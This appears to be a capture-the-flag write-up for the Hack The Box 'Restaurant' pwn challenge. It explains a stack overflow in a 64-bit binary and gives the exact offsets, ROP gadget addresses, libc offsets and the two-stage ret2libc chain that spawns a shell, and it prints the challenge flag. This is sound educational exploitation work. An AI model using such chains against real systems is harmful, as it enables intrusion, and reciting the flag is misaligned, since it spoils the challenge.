# Restaurant — WRITEUP.md
# HTB Easy pwn — Stack Buffer Overflow → ret2libc → shell

**Target:** `154.57.164.81:37726`
**Binary:** `restaurant` (non-PIE, x86-64, dynamically linked)
**Provided libc:** `libc.so.6`
**Flag:** `HTB{r3turn_2_th3_r3st4ur4nt!}`
**Difficulty:** Easy (4.9, 362 votes)
**XP:** 260

---

## 1. Recon & Binary Analysis

```bash
file restaurant
# ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked,
# interpreter /lib64/ld-linux-x86-64.so.2, not stripped

checksec --file=restaurant
# Arch:     amd64-64-little
# RELRO:    Full RELRO            (BIND_NOW)
# Canary:   no canary found
# NX:       NX enabled            (GNU_STACK RW)
# PIE:      No PIE (0x400000)
# Stripped: No
```

Key properties that shape the exploit:
- **Non-PIE** → binary code addresses are fixed (0x400000 range).
- **No stack canary** → no stack-smashing detection on the overflow.
- **NX enabled** → must ROP to libc (`system`), not shellcode on the stack.
- **Full RELRO** → GOT is read-only after startup, so we **read** the GOT for a libc leak but cannot overwrite it.

### 1.1 Relevant functions (`nm` / `objdump`)

| Function | Address | Notes |
|---|---|---|
| `main` | 0x400f68 | menu loop: `1`→`fill()`, `2`→`drink()`, else `exit` |
| `setup` | 0x400dfd | `setvbuf(stdin/stdout, _IONBF)` + `alarm(0x7f)` |
| `fill` | 0x400e4a | **vulnerable function** |
| `drink` | 0x400eed | benign |
| `color` | 0x400a4b | fixed format strings only (no format-string bug) |

`main` reads a choice with `scanf("%d", &choice)`. `fill` prints the ingredients, then:

```
400e8d  read(0, [rbp-0x20], 0x400)     # 0x400 bytes into a 32-byte buffer
400e9a  printf("Enjoy your %s\n", [rbp-0x20])   # fixed format, not attacker-controlled
```

`fill` zeroes 4 qwords at `[rbp-0x20..rbp-0x8]` (a 32-byte buffer `buf`), then `read(0, buf, 0x400)` overflows it. The **return address is at offset 40** from the start of `buf` (`buf` = `[rbp-0x20]`, return = `[rbp+8]`, difference `0x28`).

There is **no format-string vulnerability** — every `printf`/`color` uses a fixed literal. The bug is purely the stack overflow in `fill`.

---

## 2. The Vulnerability (stack overflow)

```
buf             = [rbp-0x20]  (32 bytes, zeroed)
saved rbp       = [rbp+0x00]  (8 bytes)
return address  = [rbp+0x08]  <- offset 40 from buf start

read(0, buf, 0x400)  ->  attacker sends 72+ bytes:
    [0..31]   -> buf
    [32..39]  -> saved rbp
    [40..47]  -> return address  <-- controlled
    [48..]    -> stack (ROP chain follows)
```

We control the return address and everything after it — perfect for a ROP chain.

---

## 3. ROP Gadgets / Symbols

```bash
# gadgets found by byte scan (ROPgadget / manual)
#   pop rdi ; ret   @ 0x4010a3   (bytes 5f c3)
#   ret             @ 0x400eec
ROPgadget --binary=restaurant | grep -E 'pop rdi|ret$'
```

| Item | Address |
|---|---|
| `pop rdi; ret` | 0x4010a3 |
| `ret` (alignment) | 0x400eec |
| `puts@plt` | 0x400650 |
| `puts@got` | 0x601fa8 |
| `fill` (re-entry point) | 0x400e4a |
| `exit@plt` | 0x4006d0 |

Provided libc offsets (`libc.so.6`):
- `puts` = 0x80aa0
- `system` = 0x4f550
- `/bin/sh` string = 0x1b3e1a

(For local testing on the host libc the offsets differ: `puts`=0x801a0, `system`=0x530b0, `/bin/sh`=0x1a5ea4 — the exploit selects them per target.)

---

## 4. Exploit Strategy — ret2libc (two-stage)

Because the binary only needs the libc base (it's non-PIE with a fixed GOT), we do a classic **two-stage ret2libc** over a single TCP connection:

### Stage 1 — leak `puts` from the GOT
1. Overflow `fill` with a ROP chain that calls `puts(puts@got)` to print the resolved `puts` address (6 bytes, ending in `0x7f` under this libc/ASLR layout), then `ret`s back into `fill` so we get another overflow.
2. Read the leaked 6 bytes. The "Enjoy your %s" line is printed first and coalesces with the `puts` output in the pipe — the leak is the 6 bytes ending in `0x7f` immediately after `"Enjoy your " + 40 padding + "\xa3\x10@"` (i.e. after `pop rdi;ret`'s first 3 bytes and the GOT address's null terminator).

### Stage 2 — return to libc
Compute libc base = leaked `puts` − `puts_offset`. Then overflow `fill` again with:

```
ret (alignment) ; pop rdi; ret ; binsh ; system
```

which calls `system("/bin/sh")` and drops us on a shell.

### 4.1 The stack-alignment subtlety
`system()` uses `movaps` on the stack; it requires the stack to be 16-byte aligned at the right point. Because we `ret` into `system` (not `call`), the alignment depends on the value of `rsp` at the transfer. Adding one extra `ret` gadget (`0x400eec`) before `pop rdi; ret` flips the alignment. This is **deterministic** (the stack base is page-aligned, so `rsp % 16` at a fixed instruction does not change with ASLR), and both the local and remote runs confirmed that **with** the alignment `ret` the shell spawns and **without** it the process SIGSEGVs (`poll() == -11`). The exploit always includes the alignment `ret` for stage 2.

---

## 5. Working Output (remote)

```
$ python3 solve.py
[+] leaked puts=0x7fa12475faa0 libc_base=0x7fa1246df000
uid=999(ctf) gid=999(ctf) groups=999(ctf)
HTB{r3turn_2_th3_r3st4ur4nt!}
```

We obtain a shell as `ctf` (`uid=999`) and read the flag.

---

## 6. Key Takeaways

1. A stack overflow into a fixed-format `printf` gives full control of the return address — check the read length vs. buffer size first.
2. With **no PIE + Full RELRO + NX**, the standard path is: leak a libc pointer via the GOT (`puts`), then ret2libc `system("/bin/sh")`.
3. **Stack alignment** (`movaps` in `system`) can silently kill a working-looking ROP chain — include a `ret` gadget and verify with a live shell, not just "no crash".
4. The re-entrant `fill` (call its address again) lets you leak and then ret2libc over one connection, avoiding the need for `exit` handlers.

**Flag:** `HTB{r3turn_2_th3_r3st4ur4nt!}`
